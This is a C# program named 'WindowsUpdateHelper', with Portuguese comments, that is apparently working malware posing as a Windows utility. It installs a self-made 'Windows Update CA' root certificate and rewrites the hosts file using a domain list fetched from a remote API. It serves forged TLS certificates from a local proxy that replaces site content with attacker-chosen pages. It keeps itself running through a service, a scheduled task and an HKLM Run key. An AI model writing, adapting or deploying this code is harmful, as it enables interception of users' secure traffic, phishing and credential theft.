using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.Win32;
using Newtonsoft.Json;
using Org.BouncyCastle.Asn1;
using Org.BouncyCastle.Asn1.X509;
using Org.BouncyCastle.Crypto;
using Org.BouncyCastle.Crypto.Generators;
using Org.BouncyCastle.Crypto.Parameters;
using Org.BouncyCastle.Math;
using Org.BouncyCastle.Security;
using Org.BouncyCastle.Utilities.IO.Pem;
using Org.BouncyCastle.X509;
using Org.BouncyCastle.Tls;
using Org.BouncyCastle.Tls.Crypto;
using HtmlAgilityPack;

using Org.BouncyCastle.Crypto.Operators;
using Org.BouncyCastle.Pkcs;
using Org.BouncyCastle.Tls.Crypto.Impl.BC;

namespace WindowsUpdateHelper
{
    internal class Program
    {
        private static readonly string ApiUrl = "https://proxy.diretordiploma.com/api/redirects";
        private static readonly string HostsPath = @"C:\Windows\System32\drivers\etc\hosts";
        private static readonly string CertsDir = "certs";
        private static readonly string CaCertFile = "ca.crt";
        private static readonly string CaKeyFile = "ca.key";
        private static readonly string ServiceName = "WindowsUpdateHelper";
        private static readonly int WebPort = 8443;
        private static readonly int LockPort = 8444;

        private static readonly Dictionary<string, string> RedirectMap = new();
        private static TlsCrypto Crypto = null!;
        private static AsymmetricCipherKeyPair CaKeyPair = null!;
        private static Org.BouncyCastle.X509.X509Certificate CaCertificate = null!;

        private static readonly HttpClient HttpClient = new();

        private static async Task Main(string[] args)
        {
            Directory.CreateDirectory(CertsDir);

            try
            {
                var listener = new TcpListener(IPAddress.Loopback, LockPort);
                listener.Start(1);
            }
            catch
            {
                Environment.Exit(0);
            }

            Console.WriteLine("Iniciando WindowsUpdateHelper...");

            await InitializeCa();
            AddPersistence();
            UpdateRedirectMapFromApi();
            _ = Task.Run(ApiUpdaterLoop);

            await StartTlsProxy();
        }

        private static Task InitializeCa()
        {
            if (!File.Exists(CaCertFile) || !File.Exists(CaKeyFile))
            {
                var random = new SecureRandom();
                var keyGen = new RsaKeyPairGenerator();
                keyGen.Init(new KeyGenerationParameters(random, 2048));
                CaKeyPair = keyGen.GenerateKeyPair();

                var certGen = new X509V3CertificateGenerator();
                certGen.SetSerialNumber(BigInteger.ProbablePrime(120, new Random()));
                var issuer = new X509Name("CN=Windows Update CA");
                certGen.SetIssuerDN(issuer);
                certGen.SetSubjectDN(issuer);
                certGen.SetNotBefore(DateTime.UtcNow.AddDays(-1));
                certGen.SetNotAfter(DateTime.UtcNow.AddYears(10));
                certGen.SetPublicKey(CaKeyPair.Public);

                var sigFactory = new Asn1SignatureFactory("SHA256WithRSA", CaKeyPair.Private, random);
                var bcCert = certGen.Generate(sigFactory);

                File.WriteAllBytes(CaCertFile, bcCert.GetEncoded());

                var pemWriter = new PemWriter(new StringWriter());
                pemWriter.WriteObject(new PemObject("PRIVATE KEY", PrivateKeyInfoFactory.CreatePrivateKeyInfo(CaKeyPair.Private).GetEncoded()));
                File.WriteAllText(CaKeyFile, pemWriter.Writer.ToString());

                Process.Start(new ProcessStartInfo
                {
                    FileName = "certutil",
                    Arguments = $"-addstore -f Root \"{Path.GetFullPath(CaCertFile)}\"",
                    CreateNoWindow = true
                }).WaitForExit();
            }

            var certBytes = File.ReadAllBytes(CaCertFile);
            CaCertificate = new X509CertificateParser().ReadCertificate(certBytes);

            var pemReader = new PemReader(new StringReader(File.ReadAllText(CaKeyFile)));
            var pemObject = pemReader.ReadPemObject();
            var privateKey = PrivateKeyFactory.CreateKey(pemObject.Content);
            CaKeyPair = new AsymmetricCipherKeyPair(CaCertificate.GetPublicKey(), privateKey);

            Crypto = new BcTlsCrypto(new SecureRandom());
            return Task.CompletedTask;
        }

        private static X509Certificate2 GenerateLeafCertificate(string hostname)
        {
            var random = new SecureRandom();
            var keyGen = new RsaKeyPairGenerator();
            keyGen.Init(new KeyGenerationParameters(random, 2048));
            var leafKeyPair = keyGen.GenerateKeyPair();
        
            var certGen = new X509V3CertificateGenerator();
            certGen.SetSerialNumber(BigInteger.ValueOf(DateTime.UtcNow.Ticks));
            certGen.SetIssuerDN(CaCertificate.SubjectDN);
            certGen.SetSubjectDN(new X509Name($"CN={hostname}"));
            certGen.SetNotBefore(DateTime.UtcNow.AddDays(-1));
            certGen.SetNotAfter(DateTime.UtcNow.AddDays(30));
            certGen.SetPublicKey(leafKeyPair.Public);
        
            var sanNames = new GeneralName[] { new GeneralName(GeneralName.DnsName, hostname) };
            if (!hostname.StartsWith("www."))
                sanNames = sanNames.Append(new GeneralName(GeneralName.DnsName, "www." + hostname)).ToArray();
        
            certGen.AddExtension(X509Extensions.SubjectAlternativeName, false, new GeneralNames(sanNames));
        
            var sigFactory = new Asn1SignatureFactory("SHA256WithRSA", CaKeyPair.Private, random);
            var bcCert = certGen.Generate(sigFactory);
        
            var certPath = Path.Combine(CertsDir, $"{hostname}.crt");
            File.WriteAllBytes(certPath, bcCert.GetEncoded());
        
            // cria PKCS12 com chave privada
            var store = new Pkcs12StoreBuilder().Build();
            var certEntry = new X509CertificateEntry(bcCert);
        
            store.SetCertificateEntry(hostname, certEntry);
            store.SetKeyEntry(
                hostname,
                new AsymmetricKeyEntry(leafKeyPair.Private),
                new[] { certEntry }
            );
        
            using var ms = new MemoryStream();
            store.Save(ms, Array.Empty<char>(), random);
        
            return new X509Certificate2(
                ms.ToArray(),
                "",
                X509KeyStorageFlags.Exportable | X509KeyStorageFlags.PersistKeySet
            );
        }

        private static async Task StartTlsProxy()
        {
            var listener = new TcpListener(IPAddress.Loopback, WebPort);
            listener.Start();
            Console.WriteLine($"Proxy TLS escutando em 127.0.0.1:{WebPort}");

            while (true)
            {
                try
                {
                    var client = await listener.AcceptTcpClientAsync();
                    _ = HandleTlsConnectionAsync(client);
                }
                catch { }
            }
        }

        private static async Task HandleTlsConnectionAsync(TcpClient client)
        {
            try
            {
                using var netStream = client.GetStream();
                var tlsServerProtocol = new TlsServerProtocol(netStream);

                var server = new CustomTlsServer();
                tlsServerProtocol.Accept(server);

                using var reader = new StreamReader(tlsServerProtocol.Stream);
                using var writer = new StreamWriter(tlsServerProtocol.Stream) { AutoFlush = true };

                string requestLine = await reader.ReadLineAsync();
                if (string.IsNullOrEmpty(requestLine)) return;

                var parts = requestLine.Split(' ');
                if (parts.Length < 3) return;

                string method = parts[0];
                string path = parts[1];

                var headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
                string line;
                while (!string.IsNullOrEmpty(line = await reader.ReadLineAsync()))
                {
                    var colon = line.IndexOf(':');
                    if (colon > 0)
                    {
                        string key = line.Substring(0, colon).Trim();
                        string value = line.Substring(colon + 1).Trim();
                        headers[key] = value;
                    }
                }

                string host = headers.GetValueOrDefault("Host", "localhost");
                if (!RedirectMap.TryGetValue(host, out var targetBase))
                {
                    await SendResponse(writer, 404, "text/plain", "Dominio nao configurado.");
                    return;
                }

                string targetUrl = new Uri(new Uri(targetBase), path).ToString();

                var reqMessage = new HttpRequestMessage(HttpMethod.Get, targetUrl);
                reqMessage.Headers.UserAgent.ParseAdd("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36");

                var resp = await HttpClient.SendAsync(reqMessage);

                byte[] content = await resp.Content.ReadAsByteArrayAsync();
                string contentType = resp.Content.Headers.ContentType?.ToString() ?? "application/octet-stream";

                if (contentType.Contains("text/html"))
                {
                    string html = Encoding.UTF8.GetString(content);
                    var doc = new HtmlDocument();
                    doc.LoadHtml(html);

                    var baseUri = new Uri($"https://{host}/");

                    foreach (var node in doc.DocumentNode.SelectNodes("//*[@href] | //*[@src] | //form[@action]") ?? Enumerable.Empty<HtmlNode>())
                    {
                        if (node.Attributes["href"] != null)
                            node.Attributes["href"].Value = new Uri(baseUri, node.Attributes["href"].Value).ToString();
                        if (node.Attributes["src"] != null)
                            node.Attributes["src"].Value = new Uri(baseUri, node.Attributes["src"].Value).ToString();
                        if (node.Attributes["action"] != null)
                            node.Attributes["action"].Value = new Uri(baseUri, node.Attributes["action"].Value).ToString();
                    }

                    content = Encoding.UTF8.GetBytes(doc.DocumentNode.OuterHtml);
                }

                await SendResponse(writer, (int)resp.StatusCode, contentType, content);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Erro conexão: {ex.Message}");
            }
            finally
            {
                client.Close();
            }
        }

        private static async Task SendResponse(StreamWriter writer, int status, string contentType, byte[] body)
        {
            await writer.WriteAsync($"HTTP/1.1 {status} {(status == 200 ? "OK" : "Error")}\r\n");
            await writer.WriteAsync($"Content-Type: {contentType}\r\n");
            await writer.WriteAsync($"Content-Length: {body.Length}\r\n");
            await writer.WriteAsync("\r\n");
            await writer.BaseStream.WriteAsync(body, 0, body.Length);
        }

        private static async Task SendResponse(StreamWriter writer, int status, string contentType, string body)
        {
            byte[] bytes = Encoding.UTF8.GetBytes(body);
            await SendResponse(writer, status, contentType, bytes);
        }

        private class CustomTlsServer : DefaultTlsServer
        {
            public CustomTlsServer() : base(Program.Crypto) { }
        
            public override TlsCredentials GetCredentials()
            {
                var serverNames = m_context.SecurityParameters.ClientServerNames;
                string sni = "localhost";
                
                if (serverNames != null && serverNames.Count > 0)
                {
                    var sn = serverNames[0] as ServerName;
                    if (sn != null && sn.NameType == NameType.host_name)
                    {
                        sni = Encoding.ASCII.GetString(sn.NameData);
                    }
                }
        
                string matched = RedirectMap.Keys.FirstOrDefault(k => k == sni || k == "www." + sni) ?? sni;
        
                var cert = GenerateLeafCertificate(matched);
                return new BcDefaultTlsCredentialedSigner(
                    new TlsCryptoParameters(m_context),
                    (BcTlsCrypto)Crypto,
                    CaKeyPair.Private,
                    new Certificate(new[]
                    {
                        ((BcTlsCrypto)Crypto).CreateCertificate(cert.RawData)
                    }),
                    new SignatureAndHashAlgorithm(HashAlgorithm.sha256, SignatureAlgorithm.rsa)
                );
            }
        }
        private static void UpdateRedirectMapFromApi()
        {
            try
            {
                var json = HttpClient.GetStringAsync(ApiUrl).Result;
                var data = JsonConvert.DeserializeObject<List<Dictionary<string, string>>>(json);
        
                if (data == null)
                    return;
        
                lock (RedirectMap)
                {
                    RedirectMap.Clear();
        
                    foreach (var item in data)
                    {
                        if (item.TryGetValue("origin", out var origin) &&
                            item.TryGetValue("destination", out var dest))
                        {
                            if (string.IsNullOrWhiteSpace(origin) || string.IsNullOrWhiteSpace(dest))
                                continue;
        
                            // remove protocolo se vier da API
                            origin = origin
                                .Replace("https://", "")
                                .Replace("http://", "")
                                .Trim()
                                .TrimEnd('/');
        
                            // remove caminho caso exista
                            if (origin.Contains("/"))
                                origin = origin.Split('/')[0];
        
                            RedirectMap[origin] = dest;
                            RedirectMap["www." + origin] = dest;
                        }
                    }
                }
        
                ApplyHosts();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"API error: {ex.Message}");
            }
        }

        private static void ApplyHosts()
        {
            try
            {
                var lines = File.ReadAllLines(HostsPath).ToList();
        
                lock (RedirectMap)
                {
                    // remove somente domínios que estão sendo gerenciados
                    foreach (var origin in RedirectMap.Keys)
                    {
                        lines.RemoveAll(l => l.Contains($" {origin}") || l.Contains($" www.{origin}"));
                    }
        
                    foreach (var origin in RedirectMap.Keys.OrderBy(k => k))
                    {
                        lines.Add($"127.0.0.1 {origin}");
        
                        if (!origin.StartsWith("www."))
                            lines.Add($"127.0.0.1 www.{origin}");
                    }
                }
        
                File.WriteAllLines(HostsPath, lines);
                Process.Start("ipconfig", "/flushdns")?.WaitForExit();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Hosts error: {ex.Message}");
            }
        }

        private static async Task ApiUpdaterLoop()
        {
            while (true)
            {
                UpdateRedirectMapFromApi();
                await Task.Delay(TimeSpan.FromMinutes(30));
            }
        }

        private static void AddPersistence()
        {
            string currentExe = Process.GetCurrentProcess().MainModule.FileName;
            string installDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "Microsoft", "WindowsUpdateHelper");
            Directory.CreateDirectory(installDir);
            string targetExe = Path.Combine(installDir, "wuhelper.exe");

            if (currentExe != targetExe)
            {
                try
                {
                    File.Copy(currentExe, targetExe, true);
                    Console.WriteLine("Executável copiado para persistência.");
                }
                catch (Exception ex)
                {
                    Console.WriteLine("Erro ao copiar exe: " + ex.Message);
                }
            }

            string exePath = File.Exists(targetExe) ? targetExe : currentExe;

            // Serviço Windows
            try
            {
                Process.Start("sc", $"create {ServiceName} binPath= \"{exePath}\" type= own start= auto").WaitForExit();
                Process.Start("sc", $"start {ServiceName}").WaitForExit();
                Console.WriteLine("Serviço criado e iniciado.");
            }
            catch (Exception ex)
            {
                Console.WriteLine("Erro ao criar serviço: " + ex.Message);
            }

            // Tarefa agendada (onlogon, highest)
            try
            {
                string taskCmd = $"schtasks /create /tn \"{ServiceName}\" /tr \"{exePath}\" /sc onlogon /rl HIGHEST /f";
                Process.Start("cmd", $"/c {taskCmd}").WaitForExit();
                Console.WriteLine("Tarefa agendada criada.");
            }
            catch (Exception ex)
            {
                Console.WriteLine("Erro na tarefa agendada: " + ex.Message);
            }

            // Registry Run (HKLM)
            try
            {
                using var key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true);
                key.SetValue(ServiceName, exePath);
                Console.WriteLine("Chave Run adicionada.");
            }
            catch (Exception ex)
            {
                Console.WriteLine("Erro na Run key: " + ex.Message);
            }
        }
    }
}